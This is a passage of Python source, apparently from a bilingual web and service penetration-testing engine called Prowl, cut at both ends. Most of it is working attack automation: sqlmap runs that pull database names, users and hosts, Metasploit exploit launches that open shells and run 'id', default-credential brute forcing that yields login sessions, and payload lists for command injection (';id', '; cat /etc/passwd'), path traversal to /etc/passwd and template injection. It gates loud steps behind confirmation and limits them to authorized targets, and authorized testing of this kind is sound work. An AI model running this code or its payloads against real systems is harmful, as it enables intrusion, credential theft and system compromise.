        f"Payload {payload} did not appear in any response.",
    )


# ---- Prove it: extract real data through a confirmed SQL injection ----

PROVE_FLAGS = ["--current-db", "--current-user", "--banner", "--hostname", "--dbs"]


def _parse_prove(text):
    """Pull the harmless facts sqlmap extracted (names, not full table dumps)."""
    facts = {}
    for key, pat in (
        ("current_db", r"current database:\s*'([^']+)'"),
        ("current_user", r"current user:\s*'([^']+)'"),
        ("dbms", r"banner:\s*'([^']+)'"),
        ("hostname", r"hostname:\s*'([^']+)'"),
    ):
        m = re.search(pat, text, re.I)
        if m:
            facts[key] = m.group(1)
    if "dbms" not in facts:
        m = re.search(r"back-end DBMS:\s*(.+)", text, re.I)
        if m:
            facts["dbms"] = m.group(1).strip()
    idx = text.lower().find("available databases")
    if idx != -1:
        facts["databases"] = re.findall(r"\[\*\]\s*([^\s\[\]]+)", text[idx:idx + 2000])
    return facts


def sqli_prove(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    if not which("sqlmap"):
        return _result("inconclusive", L(lang, "sqlmap is not installed in this engine.",
                                         "sqlmap n'est pas installé dans ce moteur."))
    probe = probe or {}
    level = probe.get("_level", 2)
    base_flags = ["--batch", f"--level={level}", f"--risk={_risk(level)}",
                  "--technique=BEU", "--disable-coloring", "--flush-session",
                  "--timeout=10", "--retries=1"]

    # Form entry point: target its real input fields, keeping router and submit in place.
    action = probe.get("action") or probe.get("page")
    fields = probe.get("fields") or []
    target = []
    if action and str(action).startswith("http") and fields:
        pa = urlparse(action)
        data = {k: (v[0] if v else "1") for k, v in parse_qs(pa.query).items()}
        for f in fields:
            data.setdefault(f, "1")
        base = urlunparse(pa._replace(query=""))
        testable = [f for f in fields if not SUBMIT_HINT.search(f) and f.lower() != "page"]
        if not testable:
            testable = [f for f in fields if not SUBMIT_HINT.search(f)]
        if not testable:
            return _result("inconclusive", L(lang, "This form has no input field to prove against.",
                                             "Ce formulaire n'a aucun champ de saisie contre lequel prouver."))
        target += ["-p", ",".join(testable)]
        if (probe.get("method") or "get").lower() == "post":
            target += ["-u", base, "--data", urlencode(data)]
        else:
            target += ["-u", base + "?" + urlencode(data)]
    else:
        target += ["-u", url]

    cmd = ["sqlmap"] + base_flags + target + PROVE_FLAGS + _sqlmap_auth()
    # A clean version the user can paste, without Prowl's internal noise flags.
    repro = _repro(["sqlmap"] + target + [f"--level={level}", f"--risk={_risk(level)}",
                   "--technique=BEU", "--batch"] + PROVE_FLAGS)

    code, out, err = _run(cmd, timeout=300)
    text = (out or "") + "\n" + (err or "")
    facts = _parse_prove(text)

    if facts.get("current_db") or facts.get("current_user") or facts.get("databases"):
        lines = []
        if facts.get("dbms"):
            lines.append(f"Database system: {facts['dbms']}")
        if facts.get("current_db"):
            lines.append(f"Current database: {facts['current_db']}")
        if facts.get("current_user"):
            lines.append(f"Database user: {facts['current_user']}")
        if facts.get("hostname"):
            lines.append(f"Host: {facts['hostname']}")
        if facts.get("databases"):
            lines.append(f"Databases ({len(facts['databases'])}): " + ", ".join(facts["databases"]))
        headline = " · ".join(p for p in [
            facts.get("current_db") and L(lang, f"database '{facts['current_db']}'", f"base « {facts['current_db']} »"),
            facts.get("current_user") and L(lang, f"user '{facts['current_user']}'", f"utilisateur « {facts['current_user']} »"),
            facts.get("databases") and L(lang, f"{len(facts['databases'])} databases visible", f"{len(facts['databases'])} bases visibles"),
        ] if p)
        return _result(
            "present",
            L(lang,
              "Proof pulled straight from your target through the injection: " + headline + ". "
              "This is real data read out of the database, not a guess, so the injection is genuinely exploitable.",
              "Preuve extraite directement de votre cible via l'injection : " + headline + ". "
              "Ce sont de vraies données lues dans la base, pas une supposition, donc l'injection est réellement exploitable."),
            "\n".join(lines) + "\n\n--- sqlmap ---\n" + _excerpt(text),
            reproduce=repro,
            explain=L(lang,
                      "This is the exact sqlmap command Prowl ran. The flags --current-db, --current-user and "
                      "--dbs ask the database, through the injection, for its own name, the user it runs as and "
                      "the list of databases. Swap in --dump to read a whole table.",
                      "C'est la commande sqlmap exacte que Prowl a lancée. Les options --current-db, --current-user et "
                      "--dbs demandent à la base, via l'injection, son propre nom, l'utilisateur sous lequel elle tourne et "
                      "la liste des bases. Remplacez par --dump pour lire une table entière."),
            **G(lang, "sqli"),
        )
    if re.search(r"do not(?: seem to)? (?:appear to )?be injectable|all tested.*not.*injectable|not injectable", text, re.I):
        return _result(
            "not_present",
            L(lang,
              "Could not pull data: sqlmap did not confirm a SQL injection on this entry point, so there is nothing to prove here.",
              "Impossible d'extraire des données : sqlmap n'a pas confirmé d'injection SQL sur ce point d'entrée, il n'y a donc rien à prouver ici."),
            _excerpt(text),
        )
    return _result(
        "inconclusive",
        L(lang,
          "sqlmap ran but could not extract data (the target may filter input, or the injection is blind and slow at this depth). "
          "Try a higher SQL test depth.",
          "sqlmap s'est exécuté mais n'a pas pu extraire de données (la cible filtre peut-être l'entrée, ou l'injection est aveugle et lente à cette profondeur). "
          "Essayez une profondeur de test SQL plus élevée."),
        _excerpt(text),
    )


def _excerpt(text, limit=1400):
    lines = [l for l in text.splitlines() if l.strip()]
    keep = [l for l in lines if re.search(r"parameter|inject|vulnerable|payload|type:|title:|back-end|DBMS", l, re.I)]
    chosen = keep or lines[-20:]
    out = "\n".join(chosen)
    return out[:limit]


# ---- Nuclei replay: re-run one detection template on demand ----

_NUCLEI_SEV = {"critical": "Critical", "high": "High", "medium": "Medium",
               "low": "Low", "info": "Info"}


def nuclei_replay_runner(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    if not which("nuclei"):
        return _result("inconclusive", L(lang, "nuclei is not installed in this engine.",
                                         "nuclei n'est pas installé dans ce moteur."))
    probe = probe or {}
    template_id = probe.get("template_id")
    target = probe.get("target") or url
    if not template_id:
        return _result("inconclusive", L(lang, "This detection has no template id to replay.",
                                         "Cette détection n'a pas d'identifiant de template à rejouer."))

    matches = nuclei_replay(template_id, target, cookie=_auth_cookie())
    repro = _repro(["nuclei", "-id", template_id, "-u", target])
    explain = L(lang,
                "This re-runs the single nuclei template that flagged this finding, against the same "
                "target, so you can confirm the detection still matches right now.",
                "Ceci relance le seul template nuclei qui a signalé ce résultat, contre la même "
                "cible, pour que vous puissiez confirmer que la détection correspond toujours maintenant.")

    if matches:
        m = matches[0]
        sev = _NUCLEI_SEV.get(m.get("severity", "info"), "Info")
        ev = [f"Template: {m['template_id']}", f"Matched at: {m['matched_at']}"]
        if m.get("matcher"):
            ev.append(f"Matcher: {m['matcher']}")
        if m.get("extracted"):
            ev.append("Extracted: " + ", ".join(str(x) for x in m["extracted"]))
        if m.get("reference"):
            ev.append("Reference: " + ", ".join(m["reference"][:3]))
        impact = m.get("description") or L(lang, "This detection was reproduced against the target just now.",
                                           "Cette détection vient d'être reproduite contre la cible.")
        fix = m.get("remediation") or L(lang,
            "Review the detection, apply the vendor's patch or fix, and restrict or harden the exposed service.",
            "Examinez la détection, appliquez le correctif de l'éditeur, et restreignez ou durcissez le service exposé.")
        return _result(
            "present",
            L(lang,
              f"Confirmed: nuclei matched '{m['template_id']}' again on {m['matched_at']} just now. "
              "The Phase 1 detection is reproducible, not stale.",
              f"Confirmé : nuclei a de nouveau correspondu à « {m['template_id']} » sur {m['matched_at']} à l'instant. "
              "La détection de la phase 1 est reproductible, pas périmée."),
            "\n".join(ev),
            severity=sev,
            impact=impact,
            fix=fix,
            reproduce=repro,
            explain=explain,
        )
    return _result(
        "not_present",
        L(lang,
          "nuclei did not match this template on the target just now. The earlier detection may be "
          "intermittent, already fixed, or the service was briefly unreachable.",
          "nuclei n'a pas correspondu à ce template sur la cible à l'instant. La détection précédente est peut-être "
          "intermittente, déjà corrigée, ou le service était brièvement injoignable."),
        f"Replayed {template_id} against {target} with no match.",
        reproduce=repro,
        explain=explain,
    )


# ---- service CVE confirmation (nuclei) ----

# Map an nmap product name to the nuclei tag for that software, so a confirm can run
# every template nuclei has for it (its coverage follows software, not CVSS score).
_NUCLEI_TAGS = ["jenkins", "wordpress", "tomcat", "gitlab", "grafana", "confluence",
                "jira", "drupal", "joomla", "phpmyadmin", "nginx", "tomcat", "weblogic",
                "openssh", "exchange", "citrix", "fortinet", "vmware", "gitea", "zabbix",
                "kibana", "elasticsearch", "rabbitmq", "solr", "struts", "spring"]


def _nuclei_tag(product):
    p = (product or "").lower()
    for tag in _NUCLEI_TAGS:
        if tag in p:
            return tag
    m = re.search(r"[a-z][a-z0-9]{2,}", p)
    return m.group(0) if m else ""


def cve_confirm(url, probe=None):
    """Confirm a service against the live target with nuclei: run the detection template
    for each known CVE id AND every template tagged with the detected software (nuclei's
    coverage follows software, not CVSS score, so the tag catches far more). Reports
    present (really affected) or inconclusive (version-based lead only)."""
    probe = probe or {}
    lang = probe.get("_lang", "en")
    if not which("nuclei"):
        return _result("inconclusive", L(lang, "nuclei is not installed in this engine.",
                                         "nuclei n'est pas installé dans ce moteur."))
    target = probe.get("target") or url
    cve_ids = [c for c in (probe.get("cve_ids") or []) if c][:15]
    tag = _nuclei_tag(probe.get("product") or probe.get("service"))
    if not target or (not cve_ids and not tag):
        return _result("inconclusive", L(lang, "Nothing to check for this service.",
                                         "Rien à vérifier pour ce service."))

    ids = ",".join(cve_ids)
    repro_parts = []
    if tag:
        repro_parts.append(f"nuclei -tags {tag} -u {target}")
    if ids:
        repro_parts.append(f"nuclei -id {ids} -u {target}")
    repro = _repro(repro_parts[0].split()) if len(repro_parts) == 1 else "\n".join(repro_parts)
    explain = L(lang,
                "This runs nuclei's detection templates against the live service — every template "
                f"for the detected software{' (' + tag + ')' if tag else ''} plus each known CVE — so a "
                "match means the service really is affected, not just that its version appears in a list.",
                "Ceci lance les templates de détection de nuclei contre le service en direct — tous les "
                f"templates du logiciel détecté{' (' + tag + ')' if tag else ''} plus chaque CVE connue — "
                "donc une correspondance signifie que le service est réellement affecté, pas seulement que "
                "sa version figure dans une liste.")

    cookie = _auth_cookie()
    matches = []
    if ids:
        matches += nuclei_replay(ids, target, cookie=cookie) or []
    if tag:
        matches += nuclei_tags(tag, target, cookie=cookie) or []
    # de-duplicate on template id + where it matched
    seen, uniq = set(), []
    for m in matches:
        k = (m.get("template_id"), m.get("matched_at"))
        if k not in seen:
            seen.add(k)
            uniq.append(m)
    matches = uniq

    if matches:
        confirmed = sorted({m.get("template_id") for m in matches if m.get("template_id")})
        sev = _NUCLEI_SEV.get(matches[0].get("severity", "high"), "High")
        ev = [f"{m.get('template_id')} matched at {m.get('matched_at')}" for m in matches[:6]]
        return _result(
            "present",
            L(lang,
              f"Confirmed vulnerable: nuclei matched {', '.join(confirmed)} on the live service. "
              "It is actually affected, not just version-matched.",
              f"Vulnérabilité confirmée : nuclei a trouvé {', '.join(confirmed)} sur le service en direct. "
              "Il est réellement affecté, pas seulement par correspondance de version."),
            "\n".join(ev),
            severity=sev,
            impact=L(lang,
                     "A detection template fired against the running service, so the weakness is "
                     "present and likely exploitable — the next, louder step is Metasploit.",
                     "Un template de détection a réagi sur le service en marche : la faille est "
                     "présente et probablement exploitable — l'étape suivante, plus bruyante, est Metasploit."),
            fix=L(lang,
                  "Apply the vendor patch for the confirmed CVE(s), or take the service off the public network.",
                  "Applique le correctif de l'éditeur pour la/les CVE confirmée(s), ou retire le service du réseau public."),
            reproduce=repro, explain=explain)

    return _result(
        "inconclusive",
        L(lang,
          "nuclei has no detection template for these CVEs, or the service did not match. This stays "
          "a version-based finding, not a confirmed one — treat it as a lead, not a proof.",
          "nuclei n'a pas de template de détection pour ces CVE, ou le service n'a pas réagi. Ça reste "
          "un finding basé sur la version, pas une confirmation — à prendre comme une piste, pas une preuve."),
        f"Checked {'tags=' + tag + ' ' if tag else ''}{ids} against {target} with no template match.",
        reproduce=repro, explain=explain)


# ---- service exploitation (Metasploit, confirm-before-launch) ----

def cve_exploit(url, probe=None):
    """Exploit a service through Metasploit, guided in two explicit, escalating clicks:
    (1) resolve the module (from the correlation index first, then a live search) and
    offer to launch; (2) on the loudest confirmation, launch the exploit for real over
    the local Metasploit RPC with a bind payload (so nothing has to call back to the
    NATed container), open a session, prove code execution, and keep the session alive
    so the interface can open an interactive shell on it."""
    probe = probe or {}
    lang = probe.get("_lang", "en")
    host = probe.get("host")
    port = probe.get("port")
    product = probe.get("product", "")
    version = probe.get("version", "")
    service = probe.get("service", "")
    cve_ids = [c for c in (probe.get("cve_ids") or []) if c]

    if not msf_enabled():
        return _result(
            "unsupported",
            L(lang,
              "Metasploit is not available in this engine, so Prowl can't run the exploit here.",
              "Metasploit n'est pas disponible dans ce moteur, Prowl ne peut donc pas lancer l'exploit ici."),
            severity="High")
    if not host:
        return _result("inconclusive", L(lang, "No target host for this service.",
                                         "Pas d'hôte cible pour ce service."))

    # Phase 2: the user confirmed the launch — fire the exploit for real over RPC.
    if probe.get("launch") and probe.get("module"):
        module = probe["module"]
        if not msfrpc.available():
            return _result(
                "inconclusive",
                L(lang,
                  "Metasploit is still starting inside the container (it takes a short while after the engine "
                  "boots). Wait about 30 seconds and click Launch again.",
                  "Metasploit démarre encore dans le conteneur (ça prend un court instant après le lancement du "
                  "moteur). Attends une trentaine de secondes puis reclique sur Lancer."))
        res = msfrpc.run_exploit(module, host, port)
        if res.get("opened"):
            sid = res["session_id"]
            # Run one proof command straight away so the verdict already shows access.
            proof = msfrpc.session_run(sid, "id")
            proof_out = (proof.get("output") or "").strip() if proof.get("ok") else ""
            return _result(
                "present",
                L(lang,
                  f"Exploited. {module} opened a shell on {host}:{port}. Code execution on the target is "
                  "confirmed and the session is live below, type commands in it.",
                  f"Exploité. {module} a ouvert un shell sur {host}:{port}. L'exécution de code sur la cible est "
                  "confirmée et la session est ouverte ci-dessous, tape des commandes dedans."),
                (proof_out or res.get("output", ""))[:4000], severity="Critical",
                impact=L(lang,
                         "An attacker gets code execution and a shell on the host, a full compromise of the service, often of the machine.",
                         "Un attaquant obtient l'exécution de code et un shell sur l'hôte, une compromission totale du service, souvent de la machine."),
                fix=L(lang, "Patch or take the service offline now, and treat the host as compromised.",
                      "Corrige ou retire le service maintenant, et considère l'hôte comme compromis."),
                session={"id": sid, "type": res.get("session_type", ""),
                         "host": host, "port": port, "module": module})
        return _result(
            "not_present",
            L(lang,
              f"{module} ran but no shell opened on {host}:{port}. The exploit did not land, the target may be "
              "patched or this specific service version is not the vulnerable one.",
              f"{module} s'est exécuté mais aucun shell ne s'est ouvert sur {host}:{port}. L'exploit n'a pas "
              "abouti, la cible est peut-être corrigée ou cette version précise du service n'est pas la vulnérable."),
            (res.get("output", ""))[:4000])

    # Phase 1: resolve the module and offer to launch. Nothing is launched here.
    # Correlation order: CVE, then technology, then the open service/port. Service/port
    # correlation is what catches a target whose version yields no usable CVE.
    modules = []
    for cid in cve_ids[:6]:
        for m in modules_for_cve(cid):
            if m not in modules:
                modules.append(m)
    for m in modules_for_tech(product, version):
        if m not in modules:
            modules.append(m)
    for m in modules_for_service(service, port, product):
        if m not in modules:
            modules.append(m)
    from_index = len(modules)
    for cid in cve_ids[:6]:
        for m in (msf_search(cid) or []):
            if m not in modules:
                modules.append(m)
    # Keep only real exploit modules: they are the ones that open a shell. Auxiliary and
    # DoS modules are dropped on purpose, Prowl will not fire a denial-of-service against
    # the target, and a scanner opens no session.
    had_any = bool(modules)
    modules = [m for m in modules if m.startswith("exploit/")]
    if not modules:
        if had_any:
            return _result(
                "unsupported",
                L(lang,
                  f"No Metasploit module opens a shell on this service ({product or service} {version}). "
                  "The only matches are auxiliary modules (a scanner or a denial-of-service), which Prowl will "
                  "not fire. This service is not a shell target here.",
                  f"Aucun module Metasploit n'ouvre de shell sur ce service ({product or service} {version}). "
                  "Les seules correspondances sont des modules auxiliaires (un scanner ou un déni de service), que "
                  "Prowl ne lance pas. Ce service n'est pas une cible à shell ici."))
        return _result(
            "unsupported",
            L(lang,
              f"No Metasploit exploit module matches this service ({product or service} {version}).",
              f"Aucun module d'exploit Metasploit ne correspond à ce service ({product or service} {version})."))
    chosen = modules[0]
    src = L(lang, "from Prowl's correlation index" if from_index else "from a live Metasploit search",
            "depuis l'index de corrélation de Prowl" if from_index else "depuis une recherche Metasploit en direct")
    return _result(
        "info",
        L(lang,
          f"Best match: {chosen} ({src}). Click Launch to run it against {host}:{port} and try to open a "
          "shell. This is the loudest step, only on an authorized target.",
          f"Meilleur choix : {chosen} ({src}). Clique sur Lancer pour l'exécuter contre {host}:{port} et tenter "
          "d'ouvrir un shell. C'est l'étape la plus bruyante, uniquement sur une cible autorisée."),
        "Modules:\n" + "\n".join(modules[:8]),
        severity="High",
        explain=L(lang,
                  "Prowl will run the exploit and, if it lands, give you a live terminal on the target right here.",
                  "Prowl va lancer l'exploit et, s'il aboutit, t'ouvrir un terminal en direct sur la cible ici même."),
        confirm={"attack": "cve_exploit",
                 "label_en": "Launch exploit", "label_fr": "Lancer l'exploit",
                 "probe": {"launch": True, "module": chosen}})


def cred_test(url, probe=None):
    """Test an authentication service for weak or default credentials, guided in two clicks:
    (1) show which login scanner Prowl will run and ask to confirm; (2) on the loudest
    confirmation, run the scanner over RPC with the built-in weak-credential list. On success
    it reports the valid credentials, and where the login opens a session (SSH, Telnet) it
    hands back the same interactive terminal as the exploit step."""
    probe = probe or {}
    lang = probe.get("_lang", "en")
    host = probe.get("host")
    port = probe.get("port")
    product = probe.get("product", "")
    service = probe.get("service", "")

    if not msf_enabled():
        return _result(
            "unsupported",
            L(lang, "Metasploit is not available in this engine, so Prowl can't test credentials here.",
              "Metasploit n'est pas disponible dans ce moteur, Prowl ne peut donc pas tester les identifiants ici."),
            severity="High")
    if not host:
        return _result("inconclusive", L(lang, "No target host for this service.",
                                         "Pas d'hôte cible pour ce service."))

    module = login_module_for(service, port, product)
    if not module:
        return _result(
            "unsupported",
            L(lang, f"This service ({service or product}) is not one Prowl tests credentials on.",
              f"Ce service ({service or product}) n'est pas un service dont Prowl teste les identifiants."))

    # Phase 2: the user confirmed — run the login scanner over RPC.
    if probe.get("launch"):
        if not msfrpc.available():
            return _result(
                "inconclusive",
                L(lang,
                  "Metasploit is still starting inside the container. Wait about 30 seconds and click again.",
                  "Metasploit démarre encore dans le conteneur. Attends une trentaine de secondes puis reclique."))
        res = msfrpc.run_login(module, host, port)
        creds = res.get("creds") or []
        if creds:
            listing = "\n".join(f"{u}:{p}" if p else f"{u}:(blank)" for u, p in creds)
            inline = listing.replace("\n", ", ")
            first_user = creds[0][0]
            svc = service.upper() if service else "this service"
            svc_fr = service.upper() if service else "ce service"
            sid = res.get("session_id")
            kw = {}
            if sid:
                kw["session"] = {"id": sid, "type": res.get("session_type", ""),
                                 "host": host, "port": port, "module": module,
                                 "access": service or "login", "user": first_user}
            if sid:
                summary = L(lang,
                    f"Weak passwords work on {host}:{port}: {inline}. A valid password on {svc} logs you straight "
                    f"in, so you now have a session on the machine as {first_user} — the terminal below is that "
                    "login. Type a command like id to see who you are.",
                    f"Des mots de passe faibles fonctionnent sur {host}:{port} : {inline}. Un mot de passe valide sur "
                    f"{svc_fr} te connecte directement : tu as maintenant une session sur la machine en tant que "
                    f"{first_user} — le terminal ci-dessous est cette connexion. Tape une commande comme id pour voir qui tu es.")
            else:
                summary = L(lang,
                    f"Weak passwords work on {host}:{port}: {inline}. Anyone can log in to {svc} with these.",
                    f"Des mots de passe faibles fonctionnent sur {host}:{port} : {inline}. N'importe qui peut se connecter à {svc_fr} avec.")
            return _result(
                "present", summary, listing, severity="Critical",
                impact=L(lang,
                         "Anyone can log in to this service with a well-known default password, a direct way in.",
                         "N'importe qui peut se connecter à ce service avec un mot de passe par défaut connu, une entrée directe."),
                fix=L(lang, "Change these credentials now and forbid default or weak passwords.",
                      "Change ces identifiants maintenant et interdis les mots de passe par défaut ou faibles."),
                **kw)
        return _result(
            "not_present",
            L(lang,
              f"No weak credentials from the built-in list worked on {host}:{port}.",
              f"Aucun identifiant faible de la liste intégrée n'a fonctionné sur {host}:{port}."),
            (res.get("output", ""))[:2000])

    # Phase 1: show the scanner and ask to confirm. Nothing is launched here.
    return _result(
        "info",
        L(lang,
          f"Prowl will try a short list of common weak and default credentials against {host}:{port} "
          f"with {module}. Click Launch to run it. This is a loud, brute-force step, only on an authorized target.",
          f"Prowl va essayer une courte liste d'identifiants faibles et par défaut connus contre {host}:{port} "
          f"avec {module}. Clique sur Lancer pour l'exécuter. C'est une étape bruyante de brute force, uniquement sur une cible autorisée."),
        severity="High",
        explain=L(lang,
                  "If a login works and the service gives a shell (SSH, Telnet), Prowl opens a live terminal on it here.",
                  "Si une connexion fonctionne et que le service donne un shell (SSH, Telnet), Prowl ouvre un terminal en direct dessus ici."),
        confirm={"attack": "cred_test",
                 "label_en": "Launch credential test", "label_fr": "Lancer le test d'identifiants",
                 "probe": {"launch": True}})


# ---- dispatch ----

# ---- Injection families: command injection, path traversal, SSTI, open redirect ----
# These attach to the existing query_param and form findings (any injectable input).

def _query_params(u):
    p = urlparse(u)
    return p, parse_qs(p.query)


def _send_param(p, params, name, payload):
    """GET the URL with `payload` placed in parameter `name`; don't follow redirects."""
    probe = {k: v[:] for k, v in params.items()}
    probe[name] = [payload]
    test_url = urlunparse(p._replace(query=urlencode(probe, doseq=True)))
    try:
        return requests.get(test_url, timeout=15, headers=_hdrs(), allow_redirects=False), test_url
    except requests.RequestException:
        return None, test_url


def _send_field(action, method, fields, name, payload):
    data = {f: "test" for f in fields}
    data[name] = payload
    try:
        if (method or "get").lower() == "post":
            return requests.post(action, data=data, timeout=15, headers=_hdrs(), allow_redirects=False)
        return requests.get(action, params=data, timeout=15, headers=_hdrs(), allow_redirects=False)
    except requests.RequestException:
        return None


_CMDI_PAYLOADS = [";id", "|id", "&&id", "`id`", "$(id)", "; cat /etc/passwd"]
_CMDI_RE = re.compile(r"uid=\d+\([a-z_]+\)\s+gid=\d+|root:[^:]*:0:0:")


def _cmdi_report(lang, name, payload, hit_url):
    return _result(
        "present",
        L(lang,
          f"A command injected through {name} ran on the server: the response carries the output of a "
          "system command. This is command injection — the input reaches a shell.",
          f"Une commande injectée via {name} s'est exécutée sur le serveur : la réponse contient la sortie "
          "d'une commande système. C'est de l'injection de commande — l'entrée atteint un shell."),
        f"Payload {payload!r} in {name} returned command output.",
        reproduce=_repro(["curl", hit_url]) if hit_url else None,
        explain=L(lang,
                  f"Prowl added {payload!r} to the input. The server ran it as a shell command and returned "
                  "its output (a uid/gid line or an /etc/passwd row), which proves the input is executed.",
                  f"Prowl a ajouté {payload!r} à l'entrée. Le serveur l'a exécuté comme commande shell et a "
                  "renvoyé sa sortie (une ligne uid/gid ou une ligne d'/etc/passwd), ce qui prouve que l'entrée est exécutée."),
        **G(lang, "cmdi"),
    )


def cmdi_param(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    p, params = _query_params(url)
    if not params:
        return _result("inconclusive", L(lang, "This URL has no query parameters to test.",
                                         "Cette URL n'a aucun paramètre de requête à tester."))
    for name in params:
        for payload in _CMDI_PAYLOADS:
            r, test_url = _send_param(p, params, name, payload)
            if r is not None and _CMDI_RE.search(r.text or ""):
                return _cmdi_report(lang, name, payload, test_url)
    return _result("not_present",
                   L(lang, "No command output came back, so command injection through these parameters is unlikely.",
                     "Aucune sortie de commande n'est revenue, donc une injection de commande par ces paramètres est peu probable."),
                   "No uid/passwd signature in any response.")


def cmdi_fields(url, probe=None):
    probe = probe or {}
    lang = probe.get("_lang", "en")
    action = probe.get("action") or probe.get("page") or url
    fields = [f for f in (probe.get("fields") or []) if f]
    if not fields:
        return _result("inconclusive", L(lang, "This form has no fields to test.", "Ce formulaire n'a aucun champ à tester."))
    for name in fields:
        for payload in _CMDI_PAYLOADS:
            r = _send_field(action, probe.get("method"), fields, name, payload)
            if r is not None and _CMDI_RE.search(r.text or ""):
                return _cmdi_report(lang, name, payload, None)
    return _result("not_present",
                   L(lang, "No command output came back, so command injection through these fields is unlikely.",
                     "Aucune sortie de commande n'est revenue, donc une injection de commande par ces champs est peu probable."),
                   "No uid/passwd signature in any response.")


_LFI_PAYLOADS = ["../../../../../../etc/passwd", "....//....//....//....//etc/passwd",
                 "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd"]
_LFI_RE = re.compile(r"root:[^:]*:0:0:[^:]*:/")


def _lfi_report(lang, name, payload, hit_url):
    return _result(
        "present",
        L(lang,
          f"A path-traversal payload in {name} returned the contents of /etc/passwd. The server reads a file "
          "whose path comes from the input, so files outside the web root are reachable.",
          f"Un payload de traversée de chemin dans {name} a renvoyé le contenu d'/etc/passwd. Le serveur lit un "
          "fichier dont le chemin vient de l'entrée, donc des fichiers hors de la racine web sont accessibles."),
        f"Payload {payload!r} in {name} returned an /etc/passwd row.",
        reproduce=_repro(["curl", hit_url]) if hit_url else None,
        explain=L(lang,
                  "The ../ sequences climb out of the web directory up to the filesystem root, then down to "
                  "/etc/passwd. Seeing the 'root:x:0:0:' line proves the file was read and returned.",
                  "Les séquences ../ remontent hors du dossier web jusqu'à la racine du système, puis vers "
                  "/etc/passwd. Voir la ligne « root:x:0:0: » prouve que le fichier a été lu et renvoyé."),
        **G(lang, "lfi"),
    )


def path_traversal(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    p, params = _query_params(url)
    if not params:
        return _result("inconclusive", L(lang, "This URL has no query parameters to test.",
                                         "Cette URL n'a aucun paramètre de requête à tester."))
    for name in params:
        for payload in _LFI_PAYLOADS:
            r, test_url = _send_param(p, params, name, payload)
            if r is not None and _LFI_RE.search(r.text or ""):
                return _lfi_report(lang, name, payload, test_url)
    return _result("not_present",
                   L(lang, "No file contents leaked, so path traversal through these parameters is unlikely.",
                     "Aucun contenu de fichier n'a fuité, donc une traversée de chemin par ces paramètres est peu probable."),
                   "No /etc/passwd signature in any response.")


def path_traversal_fields(url, probe=None):
    probe = probe or {}
    lang = probe.get("_lang", "en")
    action = probe.get("action") or probe.get("page") or url
    fields = [f for f in (probe.get("fields") or []) if f]
    if not fields:
        return _result("inconclusive", L(lang, "This form has no fields to test.", "Ce formulaire n'a aucun champ à tester."))
    for name in fields:
        for payload in _LFI_PAYLOADS:
            r = _send_field(action, probe.get("method"), fields, name, payload)
            if r is not None and _LFI_RE.search(r.text or ""):
                return _lfi_report(lang, name, payload, None)
    return _result("not_present",
                   L(lang, "No file contents leaked, so path traversal through these fields is unlikely.",
                     "Aucun contenu de fichier n'a fuité, donc une traversée de chemin par ces champs est peu probable."),
                   "No /etc/passwd signature in any response.")


_SSTI_A, _SSTI_B = 1009, 1013
_SSTI_PROD = str(_SSTI_A * _SSTI_B)  # 1022117 — unlikely to appear by chance
_SSTI_PAYLOADS = [f"${{{_SSTI_A}*{_SSTI_B}}}", f"{{{{{_SSTI_A}*{_SSTI_B}}}}}",
                  f"#{{{_SSTI_A}*{_SSTI_B}}}", f"<%= {_SSTI_A}*{_SSTI_B} %>",
                  f"${{{{{_SSTI_A}*{_SSTI_B}}}}}"]


def _ssti_report(lang, name, payload, hit_url):
    return _result(
        "present",
        L(lang,
          f"A template expression injected into {name} was evaluated by the server: it returned "
          f"{_SSTI_PROD}, the computed product. This is server-side template injection.",
          f"Une expression de template injectée dans {name} a été évaluée par le serveur : il a renvoyé "
          f"{_SSTI_PROD}, le produit calculé. C'est de l'injection de template côté serveur."),
        f"Payload {payload!r} in {name} evaluated to {_SSTI_PROD}.",
        reproduce=_repro(["curl", hit_url]) if hit_url else None,
        explain=L(lang,
                  f"Prowl sent {payload!r}. A plain reflection would echo the text as-is; instead the response "
                  f"contains {_SSTI_PROD} = {_SSTI_A}×{_SSTI_B}, so the template engine evaluated the expression.",
                  f"Prowl a envoyé {payload!r}. Une simple réflexion renverrait le texte tel quel ; au lieu de ça "
                  f"la réponse contient {_SSTI_PROD} = {_SSTI_A}×{_SSTI_B}, donc le moteur de templates a évalué l'expression."),
        **G(lang, "ssti"),
    )


def ssti_param(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    p, params = _query_params(url)
    if not params:
        return _result("inconclusive", L(lang, "This URL has no query parameters to test.",
                                         "Cette URL n'a aucun paramètre de requête à tester."))
    for name in params:
        for payload in _SSTI_PAYLOADS:
            r, test_url = _send_param(p, params, name, payload)
            if r is not None and _SSTI_PROD in (r.text or ""):
                return _ssti_report(lang, name, payload, test_url)
    return _result("not_present",
                   L(lang, "No template expression was evaluated, so template injection through these parameters is unlikely.",
                     "Aucune expression de template n'a été évaluée, donc une injection de template par ces paramètres est peu probable."),
                   f"{_SSTI_PROD} did not appear in any response.")


def ssti_fields(url, probe=None):
    probe = probe or {}
    lang = probe.get("_lang", "en")
    action = probe.get("action") or probe.get("page") or url
    fields = [f for f in (probe.get("fields") or []) if f]
    if not fields:
        return _result("inconclusive", L(lang, "This form has no fields to test.", "Ce formulaire n'a aucun champ à tester."))
    for name in fields:
        for payload in _SSTI_PAYLOADS:
            r = _send_field(action, probe.get("method"), fields, name, payload)
            if r is not None and _SSTI_PROD in (r.text or ""):
                return _ssti_report(lang, name, payload, None)
    return _result("not_present",
                   L(lang, "No template expression was evaluated, so template injection through these fields is unlikely.",
                     "Aucune expression de template n'a été évaluée, donc une injection de template par ces champs est peu probable."),
                   f"{_SSTI_PROD} did not appear in any response.")


_REDIR_PARAMS = {"next", "url", "redirect", "redir", "return", "returnurl", "return_url", "goto",
                 "dest", "destination", "continue", "r", "u", "target", "redirect_uri", "callback",
                 "link", "out", "to", "returnto", "return_to"}
_REDIR_CANARY = "prowl-redirect.example"
_REDIR_PAYLOADS = [f"https://{_REDIR_CANARY}/", f"//{_REDIR_CANARY}/"]


def open_redirect(url, probe=None):
    lang = (probe or {}).get("_lang", "en")
    p, params = _query_params(url)
    targets = [n for n in params if n.lower() in _REDIR_PARAMS]
    if not targets:
        return _result("not_present",
                       L(lang, "No parameter looks like a redirect target, so open redirect does not apply here.",
